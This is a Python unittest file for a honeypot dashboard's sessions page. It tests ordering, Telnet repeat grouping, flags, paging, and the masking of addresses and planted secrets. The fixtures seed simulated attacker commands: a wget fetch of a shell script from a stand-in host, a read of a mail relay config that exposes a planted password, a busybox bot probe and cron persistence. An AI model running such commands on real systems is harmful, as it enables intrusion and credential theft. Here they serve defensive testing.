"""/consoles/sessions (uninvited/pages_sessions.py): the sessions list ordered by start time, the machine
filter as real links, the pager, flags, the Telnet repetition grouped, and one session opened on demand
with its transcript in a server-rendered pane.

Masking, keys and escaping are checked the way tests/test_pages_consoles.py checks /consoles. No network."""
import os
import re
import tempfile
import time
import unittest
from pathlib import Path

from uninvited import honeytrap, pages_sessions as ps, receipts, routes
from uninvited.core import Config, Knock
from uninvited.keys import KeyMint
from uninvited.store import Store

from tests.test_pages_consoles import DASHES, DOT, EMOJI, EVIL, IPV4, parse

ROOT = Path(__file__).resolve().parent.parent
DS = ROOT / "static" / "ds"
SOURCES = [ROOT / "uninvited" / "pages_sessions.py", DS / "sessions.css", Path(__file__)]

HIDDEN = "192.0.2.4"
OTHER = "192.0.2.44"
THIRD = "198.51.100.77"
SSH_IP = "203.0.113.9"
BOT_IP = "203.0.113.50"
IIS_IP = "198.51.100.20"
DL = "wg" + "et"
SCRIPT = [{"cmd": "enable", "out": ""}, {"cmd": "system", "out": ""}, {"cmd": "sh", "out": ""},
          {"cmd": "/bin/busybox ECCHI", "out": "ECCHI: applet not found"}]


def planted(name):
    for secret, label in honeytrap.SECRETS:
        if label == name and isinstance(secret, str):
            return secret
    raise AssertionError(name)


class Seeded(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.db = os.path.join(self.tmp, "t.db")
        self.store = Store(self.db)
        self.now = n = int(time.time())
        self.mail_pw = planted("mail password")

        # SSH on mail, started n-900: a planted secret shown, a download asked for, own address and markup.
        self.knock("SSH", SSH_IP, n - 900, "admin", [{"cmd": "uname -a", "out": "Linux mail"}])
        self.knock("SSH", SSH_IP, n - 890, "admin", [{"cmd": "cat /etc/mail/relay.conf",
                                                      "out": f"pass={self.mail_pw}", "honey": True}])
        self.knock("SSH", SSH_IP, n - 870, "admin", [{"cmd": f"echo {EVIL} from {SSH_IP} to {OTHER}", "out": EVIL}])
        self.knock("SSH", SSH_IP, n - 860, "admin", [{"cmd": f"{DL} http://{THIRD}/x.sh", "out": "",
                                                      "fetch": [{"tool": DL, "url": f"http://{THIRD}/x.sh"}]}])
        # A long session that STARTED earliest but ENDED last: start order puts it after the SSH one.
        self.knock("SSH", "198.51.100.9", n - 1500, "root", [{"cmd": "w", "out": ""}])
        for i in range(1, 6):
            self.knock("SSH", "198.51.100.9", n - 1500 + i * 280, "root",
                       [{"cmd": "crontab -l", "out": "", "persist": [{"kind": "cron", "what": "x"}]}])

        # A Telnet bot: the same script every 20 minutes (gap sessions merge) then 50 minutes later
        # (a separate gap session, merged as a repeat), then a different script 50 minutes after that.
        base = n - 4 * 3600
        for t in (0, 1200, 2400, 2400 + 3000):
            self.knock("TNET", BOT_IP, base + t, "root", SCRIPT, port=23)
        self.knock("TNET", BOT_IP, base + 5400 + 3000, "root", [{"cmd": "cat /proc/cpuinfo", "out": ""}], port=23)

        # IIS NemesIIS on SRV-WEB04, with a hidden address inside a command.
        self.knock("IIS", IIS_IP, n - 300, None, [{"cmd": f"ping -n 1 {HIDDEN}", "out": "Pinging"}],
                   port=80, extra={"emulated": "nemesiis-vulnerable"})

        # Hidden visitor and research scanner: never listed.
        self.knock("TNET", HIDDEN, n - 100, "root", [{"cmd": "hidden-visitor-cmd", "out": ""}], port=23)
        self.knock("SSH", "198.51.100.200", n - 90, "root", [{"cmd": "research-scanner-cmd", "out": ""}], kind="research")

        self.cfg = Config({"database": self.db, "site": {}, "dashboard": {"hide": [HIDDEN]},
                           "services": [{"proto": "SSH", "port": 22}, {"proto": "TNET", "port": 23},
                                        {"proto": "IIS", "port": 80}]})
        self.mint = KeyMint(self.store, [HIDDEN])
        self.data = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now)

    def tearDown(self):
        self.store.close()

    def knock(self, proto, ip, ts, user, steps, port=22, extra=None, kind="attack"):
        k = Knock(proto=proto, ip=ip, port=port, ts=ts, username=user, detail={"shell": steps, **(extra or {})})
        k.kind, k.iso, k.country = kind, "NL", "The Netherlands"
        self.store.record(k)

    def row(self, ip24, machine=None):
        return next(r for r in self.data["sessions"] if r["ip24"] == ip24 and (machine is None or r["machine"] == machine))

    # ---------------------------------------------------------------- data

    def test_newest_first_by_start_time(self):
        starts = [r["start"] for r in self.data["sessions"]]
        self.assertEqual(starts, sorted(starts, reverse=True))
        order = [r["ip24"] for r in self.data["sessions"]]
        self.assertLess(order.index(SSH_IP), order.index("198.51.100.9"))
        long = next(r for r in self.data["sessions"] if r["start"] == self.now - 1500)
        self.assertEqual(long["end"], self.now - 100)          # ended last, still listed by its start

    def test_hidden_and_research_left_out(self):
        text = repr(self.data) + ps.sessions_body(self.data)
        self.assertNotIn("hidden-visitor-cmd", text)
        self.assertNotIn("research-scanner-cmd", text)

    def test_telnet_repetition_is_one_session_with_runs(self):
        bots = [r for r in self.data["sessions"] if r["ip24"] == BOT_IP and r["machine"] == "mail"
                and r["proto"] == "TNET"]
        self.assertEqual(len(bots), 2)
        newer, older = bots
        self.assertEqual(older["runs"], 4)
        self.assertEqual(older["scripts"], 1)
        self.assertEqual(older["lines"], 16)
        self.assertEqual(older["distinct"], 4)
        self.assertEqual(newer["runs"], 1)
        self.assertEqual(newer["first"], "cat /proc/cpuinfo")

    def test_merge_needs_the_same_scripts_and_the_window(self):
        doors = {"TNET": "mail"}
        a = [{"ip": "x", "proto": "TNET", "ts": 0, "steps": SCRIPT}]
        b = [{"ip": "x", "proto": "TNET", "ts": 3000, "steps": SCRIPT}]
        c = [{"ip": "x", "proto": "TNET", "ts": 3000 + ps.REPEAT_WINDOW + 1, "steps": SCRIPT}]
        d = [{"ip": "x", "proto": "TNET", "ts": 3100, "steps": [{"cmd": "id"}]}]
        self.assertEqual(len(ps.merge_repeats([a, b], doors)), 1)
        self.assertEqual(len(ps.merge_repeats([a, b, c], doors)), 2)
        self.assertEqual(len(ps.merge_repeats([a, d], doors)), 2)

    def test_flags(self):
        ssh = next(r for r in self.data["sessions"] if r["proto"] == "SSH" and r["start"] == self.now - 900)
        self.assertEqual(ssh["flags"], ["download"])
        long = next(r for r in self.data["sessions"] if r["start"] == self.now - 1500)
        self.assertEqual(long["flags"], ["persistence"])
        self.knock("SSH", "198.18.0.9", self.now - 50, "[mail password]", [{"cmd": "id", "out": ""}])
        self.knock("SSH", "198.18.0.10", self.now - 40, "root", [{"cmd": "x", "out": "", "reuse_label": "database password"}])
        d = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now)
        self.assertEqual([r["flags"] for r in d["sessions"][:2]], [["planted"], ["planted"]])
        web = self.row(IIS_IP, "srv-web04")
        self.assertEqual(web["flags"], ["nemesiis"])

    def test_filter_by_machine(self):
        d = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, machine="srv-web04")
        self.assertEqual({r["machine"] for r in d["sessions"]}, {"srv-web04"})
        self.assertEqual(d["status"], 200)
        bad = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, machine="../etc")
        self.assertEqual(bad["status"], 404)
        body = ps.sessions_body(d)
        self.assertIn(f'href="{routes.url_for("sessions", query={"machine": "mail"})}"', body.replace("&amp;", "&"))
        self.assertIn('aria-current="page"', body)

    def test_pager_fifty_per_page(self):
        for i in range(60):
            self.knock("SSH", f"198.18.{i}.1", self.now - 20000 - i * 10, "root", [{"cmd": f"echo {i}", "out": ""}])
        d1 = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now)
        self.assertEqual(len(d1["sessions"]), ps.PER_PAGE)
        self.assertEqual(d1["pages"], 2)
        d2 = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, page="2")
        self.assertEqual(len(d2["sessions"]), d1["total"] - ps.PER_PAGE)
        self.assertIn('rel="prev"', ps.sessions_body(d2))
        self.assertIn('rel="next"', ps.sessions_body(d1))
        self.assertEqual(ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, page="9")["status"], 404)
        self.assertEqual(ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, page="x")["status"], 404)

    def test_phone_markup_short_rows_and_show_all(self):
        for i in range(60):
            self.knock("SSH", f"198.18.{i}.1", self.now - 20000 - i * 10, "root", [{"cmd": f"echo {i}", "out": ""}])
        body = ps.sessions_body(ps.sessions_data(self.store, self.cfg, self.mint, now=self.now))
        self.assertIn('class="tbl dense ik-t ss-t"', body)            # sessions.css: two-line rows on phones
        self.assertIn(f'<a class="ss-all m-tog" id="ss-all" href="#ss-all">Show all {ps.PER_PAGE} sessions on this page</a>',
                      body)
        self.assertEqual(body.count('id="ss-all"'), 1)
        self.assertIn('<span class="ss-narrow">', body)
        self.assertIn('<span class="ss-wide">', body)
        css = (ROOT / "static" / "ds" / "sessions.css").read_text(encoding="utf-8")
        self.assertIn("@media (max-width: 767px)", css)
        self.assertIn(f"tr:nth-child(n+{ps.PHONE_ROWS + 1})", css)

    def test_phone_tap_targets(self):
        css = (ROOT / "static" / "ds" / "sessions.css").read_text(encoding="utf-8")
        before, phone = css.split("@media (max-width: 767px) {", 1)
        self.assertIn(".ss-filter a { height: 40px; }", phone)          # 26 px from 768 px up
        self.assertIn("height: 26px", before)
        self.assertIn(".ss .ss-t a.ip { display: inline-block; padding: 12px 0; margin: -12px 0; }", phone)
        self.assertIn(".ss .ss-t a.ss-open { display: inline-block; padding: 14px 12px; margin: -14px -12px; }", phone)

    def test_full_window_drops_sessions_that_may_be_cut(self):
        d = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, read_rows=5)
        self.assertTrue(d["window_full"])
        oldest_read = self.now - 900                     # the 5 newest rows reach back to n-900 at most
        for r in d["sessions"]:
            self.assertGreater(r["start"], oldest_read - 1 - 0)

    # ---------------------------------------------------------------- the opened session

    def test_open_renders_the_transcript_once_per_script(self):
        bot = next(r for r in self.data["sessions"] if r["proto"] == "TNET" and r["runs"] == 4)
        self.assertRegex(bot["open"], ps.OPEN_RE)
        d = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, open=bot["open"])
        self.assertEqual(d["status"], 200)
        cmds = [l["cmd"] for l in d["open"]["transcript"] if l["kind"] == "cmd"]
        self.assertEqual(cmds, [s["cmd"] for s in SCRIPT])
        notes = " ".join(l["text"] for l in d["open"]["transcript"] if l["kind"] == "note")
        self.assertIn("3 runs repeated", notes)
        body = ps.sessions_body(d)
        self.assertIn('id="session"', body)
        self.assertIn('class="term"', body)
        self.assertIn("REPLAY", body)
        self.assertEqual(parse(body).errors, [])

    def test_open_unknown_or_malformed_is_404(self):
        for tok in ("nope", "123.abc.mail", f"{self.now}.{'a' * 16}.mail"):
            d = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, open=tok)
            self.assertEqual(d["status"], 404, tok)
            self.assertIn("Session not found", ps.sessions_body(d))

    def test_open_token_carries_no_address(self):
        for r in self.data["sessions"]:
            self.assertIsNone(IPV4.search(r["open"]))
            _start, key, _mid = ps.parse_open(r["open"])
            self.assertEqual(self.mint.ip_for(key) is not None, True)

    def test_opened_session_shows_the_visitor_masks_others_and_labels_planted_values(self):
        ssh = next(r for r in self.data["sessions"] if r["proto"] == "SSH" and r["start"] == self.now - 900)
        d = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now, open=ssh["open"])
        page = ps.sessions_page(d)
        self.assertNotIn(self.mail_pw, page)
        self.assertIn(f'<span class="mono">{SSH_IP}</span>', page)   # the visitor, in full
        cmds = [l.get("cmd") or "" for l in d["open"]["transcript"]]
        self.assertTrue(any(f"from {SSH_IP} to this server" in c for c in cmds), cmds)   # its own address whole
        self.assertNotIn(OTHER, page)                                  # a neighbour of the hidden address
        self.assertNotIn(EVIL, page)
        self.assertNotIn("<script>alert", page)
        self.assertIsNone(re.search(r"192" + DOT + r"0" + DOT + r"2" + DOT + r"4(?![\d])", page))
        self.assertIn("hxxp", page)

    # ---------------------------------------------------------------- rendering

    def test_page_is_well_formed_with_real_links_and_known_receipts(self):
        page = ps.sessions_page(self.data)
        t = parse(page)
        self.assertEqual(t.errors, [])
        self.assertIn("table", [tag for tag, _ in t.tags])
        self.assertEqual(receipts.unknown_in_html(page), [])
        for tag, a in t.tags:
            if tag == "a" and a.get("class") == "ip":
                self.assertEqual(routes.match(a["href"])[0], "ip")
            if tag == "a" and a.get("href", "").startswith("/consoles/sessions"):
                self.assertIsNone(IPV4.search(a["href"]))
        self.assertIn('content="noindex', page)

    def test_only_visitor_addresses_are_shown_in_full(self):
        page = ps.sessions_page(self.data)
        visitors = {SSH_IP, BOT_IP, IIS_IP, "198.51.100.9"}
        for m in IPV4.finditer(page):
            self.assertIn(m.group(0), visitors, m.group(0))
        for ip in visitors:
            self.assertIn(f'<span class="mono">{ip}</span>', page)
        self.assertNotIn(".x</span>", page)

    def test_private_sources_are_left_out(self):
        vpn = "10.66.0.2"
        for ip in (vpn, "192.168.7.9"):
            self.knock("SSH", ip, self.now - 60, "root", [{"cmd": f"private-cmd-{ip}", "out": ""}])
        d = ps.sessions_data(self.store, self.cfg, self.mint, now=self.now)
        text = repr(d) + ps.sessions_page(d)
        for ip in (vpn, "192.168.7.9"):
            self.assertNotIn(ip, text)
            self.assertNotIn(f"private-cmd-{ip}", text)

    def test_empty_store(self):
        db = os.path.join(self.tmp, "e.db")
        st = Store(db)
        try:
            d = ps.sessions_data(st, self.cfg, KeyMint(st), now=self.now)
            self.assertEqual(d["sessions"], [])
            body = ps.sessions_body(d)
            self.assertIn("No recorded session", body)
            self.assertEqual(parse(body).errors, [])
        finally:
            st.close()

    def test_sources_follow_the_house_rules(self):
        for p in SOURCES:
            raw = p.read_bytes()
            self.assertNotIn(b"\r\n", raw, p)
            text = raw.decode("utf-8")
            self.assertIsNone(DASHES.search(text), p)
            self.assertIsNone(EMOJI.search(text), p)
            self.assertNotIn("innerHTML", text.replace('"innerHTML"', ""), p)


if __name__ == "__main__":
    unittest.main()
